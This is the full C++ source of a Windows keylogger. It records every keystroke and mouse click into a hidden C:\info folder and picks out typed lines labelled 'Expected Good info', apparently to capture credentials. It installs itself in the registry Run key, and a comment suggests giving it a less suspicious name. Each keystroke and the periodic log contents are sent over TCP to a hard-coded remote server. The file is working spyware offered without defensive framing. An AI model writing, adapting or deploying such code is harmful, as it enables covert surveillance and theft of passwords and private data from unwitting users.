#define WIN32_LEAN_AND_MEAN
#define _WINSOCK_DEPRECATED_NO_WARNINGS
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <iostream>
#include <fstream> 
#include <string>
#include <vector>
#pragma comment(lib, "ws2_32.lib") 
using namespace std;

//*****************************************************************************************************************Global Variables
const int BUFFER_SIZE = 30;
int clicksKeyBoard = 0, clicksMouse = 0, enter = 0, backSpace = 0, shift = 0, totalClicks = 0, statNum=1;
vector<string> MaybeGoodInfo;
ofstream logFile;
//*****************************************************************************************************************Functions


//function to send to server
void sendToServer(const string& message) {
    // Define server parameters
    const char* serverIP = "192.168.1.7"; //server's IP
    int serverPort = 12345; 

    // Initialize Winsock
    WSADATA wsaData;
    WSAStartup(MAKEWORD(2, 2), &wsaData);

    // Create a socket
    SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (sock == INVALID_SOCKET) {
        cerr << "Could not create socket: " << WSAGetLastError() << endl;
        return;
    }

    // Define the server address
    sockaddr_in serverAddr;
    serverAddr.sin_family = AF_INET;
    serverAddr.sin_port = htons(serverPort);

    // Use inet_pton instead of inet_addr
    if (inet_pton(AF_INET, serverIP, &serverAddr.sin_addr) <= 0) {
        cerr << "Invalid address/ Address not supported: " << WSAGetLastError() << endl;
        closesocket(sock);
        WSACleanup();
        return;
    }

    // Connect to the server
    if (connect(sock, (SOCKADDR*)&serverAddr, sizeof(serverAddr)) == SOCKET_ERROR) {
        cerr << "Connection failed: " << WSAGetLastError() << endl;
        closesocket(sock);
        WSACleanup();
        return;
    }

    // Send the message
    send(sock, message.c_str(), message.size(), 0);

    // Clean up
    closesocket(sock);
    WSACleanup();
}

//this 2 functions to read log.txt and send it to server
string readLogFile(const string& filePath) {
    ifstream file(filePath);
    string content((istreambuf_iterator<char>(file)), istreambuf_iterator<char>());
    return content;
}
void sendLogFileContent(const string& filePath) {
    string content = readLogFile(filePath);
    sendToServer(content);
}



// Function to shift keys in the buffer
void shiftLeft(string keyBuffer[], string pressedKey) 
{
    for (int i = 0; i < BUFFER_SIZE - 1; i++) {   //[1, 2, 3] -> [2, 3, 4]
        keyBuffer[i] = keyBuffer[i + 1];
    }
    keyBuffer[BUFFER_SIZE - 1] = pressedKey;
}

//function to filter expected good info
string goodInfo(string arr[])
{
    string info = "";
    for (int i = 0; i < BUFFER_SIZE; i++) 
    {
        if (arr[i] == "[SPACE]")
        {
            info += " ";
        }
        else if (arr[i] == "[ENTER]")
        {
            break;
        }
        else if (arr[i] == "[BackSpace]")
        {
            info.pop_back();
        }
        else if (arr[i] == "[ESCAPE]" || arr[i] == "[TAB]" || arr[i] == "[ALT]" ||
            arr[i] == "[CAPS]" || arr[i] == "[RCtrl]" || arr[i] == "[LCtrl]" ||
            arr[i] == "[HOME]" || arr[i] == "[LeftArrow]" || arr[i] == "[RightArrow]" ||
            arr[i] == "[UpArrow]" || arr[i] == "[DownArrow]" || arr[i] == "[LeftClick]" || arr[i] == "[RightClick]")
        {
            continue;
        }
        else
        {
            info += arr[i];
        }
    }

    if (info.length() <= 3)
    {
        return ".";
    }
    else
    {
        return info;
    }
}
// Function to handle closing event and print analytics
BOOL WINAPI consoleHandler(DWORD signal) {
    if (signal == CTRL_CLOSE_EVENT || signal == CTRL_C_EVENT || signal == CTRL_BREAK_EVENT || signal == CTRL_SHUTDOWN_EVENT) {
        // Get the current time
        SYSTEMTIME time2;
        GetLocalTime(&time2);
        logFile << "\n========================================================================" << endl;
        logFile << "Time: " << time2.wHour << " H, " << time2.wMinute << " min, " << time2.wSecond << " Sec" << endl;
        logFile << "Analytics:\nTotal clicks: " << (clicksKeyBoard + clicksMouse) << " Click" << endl;
        logFile << "KeyBoard Clicks: " << clicksKeyBoard << " Clicks" << endl;
        logFile << "Mouse Clicks: " << clicksMouse << " Clicks" << endl;
        logFile << "Enter pressed: " << enter << " times" << endl;
        logFile << "BackSpace pressed: " << backSpace << " times" << endl;
        logFile << "Shift pressed: " << shift << " times" << endl;
        logFile << "Expected Good info: \n";
        for (int i = 0; i < MaybeGoodInfo.size(); i++)
        {
            logFile << MaybeGoodInfo.at(i) << endl;
        }
        logFile << "\n========================================================================" << endl;

        logFile.close();

        sendLogFileContent("C:\\info\\log.txt");
        return TRUE;  // Signal handled successfully
    }
    return FALSE;
}

//Add .exe file to startup
void addToStartup(const string& exePath) {
    HKEY hKey;
    const char* regPath = "Software\\Microsoft\\Windows\\CurrentVersion\\Run";
    const char* valueName = "MyKeylogger";  // You can name it something less suspicious

    // Open the registry key
    if (RegOpenKeyEx(HKEY_CURRENT_USER, regPath, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        // Set the value to the executable path
        RegSetValueEx(hKey, valueName, 0, REG_SZ, (const BYTE*)exePath.c_str(), exePath.size() + 1);
        RegCloseKey(hKey);
        cout << "Keylogger added to startup successfully.\n";
    }
    else {
        cout << "Failed to open registry key.\n";
    }
}

//*****************************************************************************************************************Main



int WinMain(
    HINSTANCE hInstance,
    HINSTANCE hPrevInstance,
    LPSTR     lpCmdLine,
    int       nShowCmd
)

//int main() 

{
    char exePath[MAX_PATH];
    GetModuleFileName(NULL, exePath, MAX_PATH);
    addToStartup(exePath);


    SYSTEMTIME time;
    GetLocalTime(&time);

    string directory = "C:\\info";
    string filePath = directory + "\\log.txt";

    if (CreateDirectory(directory.c_str(), NULL) || ERROR_ALREADY_EXISTS == GetLastError()) {          //creat file and directory
        // Set the directory to hidden
        SetFileAttributes(directory.c_str(), FILE_ATTRIBUTE_HIDDEN);

        // Directory created or already exists, now open the log file
        logFile.open(filePath, ios::out | ios::trunc);

        if (!logFile) {
            cerr << "Error opening log file!" << endl;
            return 1;  // Exit if the file couldn't be opened
        }
    }
    logFile << "\n=======KeyLoggerActivated=======" << " Time: " << time.wHour << " H, " << time.wMinute << " min, " << time.wSecond << " Sec" << endl;
     
    // Register the console control handler
    SetConsoleCtrlHandler(consoleHandler, TRUE);

    string keyBuffer[BUFFER_SIZE] = { "" };

    bool exitFlag = false;
    while (!exitFlag) {  // Loop until the f9 key is pressed
        Sleep(5);
        for (int i = 0; i <= 255; i++) {
            if (GetAsyncKeyState(i) & 0b1) {  // If a key is pressed

                string pressedKey;
                if (i == VK_F9) {
                    exitFlag = true;  // Set exit flag when F9 is pressed
                    break;  // Exit the for loop
                }

                switch (i) {
                case VK_ESCAPE:
                    pressedKey = "[ESCAPE]";
                    break;
                case VK_SPACE:
                    pressedKey = "[SPACE]";
                    break;
                case VK_RETURN:
                    pressedKey = "[ENTER]";
                    enter++;
                    break;
                case VK_BACK:
                    pressedKey = "[BackSpace]";
                    backSpace++;
                    break;
                case VK_TAB:
                    pressedKey = "[TAB]";
                    break;
                case VK_MENU:
                    pressedKey = "[ALT]";
                    break;
                case VK_CAPITAL:
                    pressedKey = "[CAPS]";
                    break;
                case VK_LSHIFT:
                    pressedKey = "[LSHIFT]";
                    shift++;
                    break;
                case VK_RSHIFT:
                    pressedKey = "[RSHIFT]";
                    shift++;
                    break;
                case VK_LCONTROL:
                    pressedKey = "[LCtrl]";
                    break;
                case VK_RCONTROL:
                    pressedKey = "[RCtrl]";
                    break;
                case VK_HOME:
                    pressedKey = "[HOME]";
                    break;
                case VK_LEFT:
                    pressedKey = "[LeftArrow]";
                    break;
                case VK_RIGHT:
                    pressedKey = "[RightArrow]";
                    break;
                case VK_UP:
                    pressedKey = "[UpArrow]";
                    break;
                case VK_DOWN:
                    pressedKey = "[DownArrow]";
                    break;
                case 1:
                    pressedKey = "[LeftClick]";
                    break;
                case 2:
                    pressedKey = "[RightClick]";
                    break;
                case 186:
                    pressedKey = ";";
                    break;
                case 222:
                    pressedKey = "'";
                    break;
                case 188:
                    pressedKey = ",";
                    break;
                case 190:
                    pressedKey = ".";
                    break;
                case 191:
                    pressedKey = "/";
                    break;
                case 192:
                    pressedKey = "`";
                    break;
                case 189:
                    pressedKey = "-";
                    break;
                case 187:
                    pressedKey = "=";
                    break;
                case 220:
                    pressedKey = "\\";
                    break;
                case 219:
                    pressedKey = "[";
                    break;
                case 221:
                    pressedKey = "]";
                    break;
                default:
                    pressedKey = string(1, char(i));  // Convert char to string
                    break;
                }

                // Shift the buffer and add the new key (string)
                shiftLeft(keyBuffer, pressedKey);

                if (pressedKey == "[ESCAPE]" || pressedKey == "[ENTER]" || pressedKey == "[TAB]" || pressedKey == "[ALT]" ||
                    pressedKey == "[CAPS]" || pressedKey == "[RCtrl]" || pressedKey == "[LCtrl]"
                    || pressedKey == "[HOME]" || pressedKey == "[LeftArrow]" || pressedKey == "[RightArrow]" || pressedKey == "[UpArrow]" || pressedKey == "[DownArrow]") {
                    cout << " " << pressedKey << endl;
                    logFile << pressedKey << endl;
                    sendToServer(pressedKey);
                    totalClicks++;
                    clicksKeyBoard++;
                }
                else if (pressedKey == "[LeftClick]" || pressedKey == "[RightClick]") {
                    cout << pressedKey << endl;
                    logFile << pressedKey << endl;
                    sendToServer(pressedKey);
                    totalClicks++;
                    clicksMouse++;
                }
                else {
                    cout << pressedKey;
                    logFile << pressedKey;
                    sendToServer(pressedKey);
                    totalClicks++;
                    clicksKeyBoard++;
                }

                if (pressedKey == "[ENTER]")
                {
                    string tempInfo = goodInfo(keyBuffer);
                    MaybeGoodInfo.push_back(tempInfo);


                    for (int j = 0; j < BUFFER_SIZE; j++) {
                        keyBuffer[j] = ""; // Resetting the buffer
                    }
                }
                
                if((totalClicks)==500)  //getStats after ammount of clicks
                {
                    SYSTEMTIME time3;
                    GetLocalTime(&time3);
                    logFile << "\n========================================================================" << endl;
                    logFile << "Time: " << time3.wHour << " H, " << time3.wMinute << " min, " << time3.wSecond << " Sec" << endl;
                    logFile << "Analytics Number: " << statNum <<"\nTotal clicks: " << (clicksKeyBoard + clicksMouse) << " Click" << endl;
                    logFile << "KeyBoard Clicks: " << clicksKeyBoard << " Clicks" << endl;
                    logFile << "Mouse Clicks: " << clicksMouse << " Clicks" << endl;
                    logFile << "Enter pressed: " << enter << " times" << endl;
                    logFile << "BackSpace pressed: " << backSpace << " times" << endl;
                    logFile << "Shift pressed: " << shift << " times" << endl;
                    logFile << "Expected Good info: \n";
                    for (int i = 0; i < MaybeGoodInfo.size(); i++)
                    {
                        logFile << MaybeGoodInfo.at(i) << endl;
                    }
                    logFile << "\n========================================================================" << endl;

                    logFile.flush();
                    sendLogFileContent("C:\\info\\log.txt");

                    totalClicks = 0;
                    statNum++;
                }
            }
        }
    }

    SYSTEMTIME time2;
    GetLocalTime(&time2);
    logFile << "\n========================================================================" << endl;
    logFile << "Time: " << time2.wHour << " H, " << time2.wMinute << " min, " << time2.wSecond << " Sec" << endl;
    logFile << "Analytics:\nTotal clicks: " << (clicksKeyBoard + clicksMouse) << " Click" << endl;
    logFile << "KeyBoard Clicks: " << clicksKeyBoard << " Clicks" << endl;
    logFile << "Mouse Clicks: " << clicksMouse << " Clicks" << endl;
    logFile << "Enter pressed: " << enter << " times" << endl;
    logFile << "BackSpace pressed: " << backSpace << " times" << endl;
    logFile << "Shift pressed: " << shift << " times" << endl;
    logFile << "Expected Good info: \n";
    for (int i = 0; i < MaybeGoodInfo.size(); i++)
    {
        logFile << MaybeGoodInfo.at(i) << endl;
    }
    logFile << "\n========================================================================" << endl;

    logFile.close();

    sendLogFileContent("C:\\info\\log.txt");

    return 0;
}
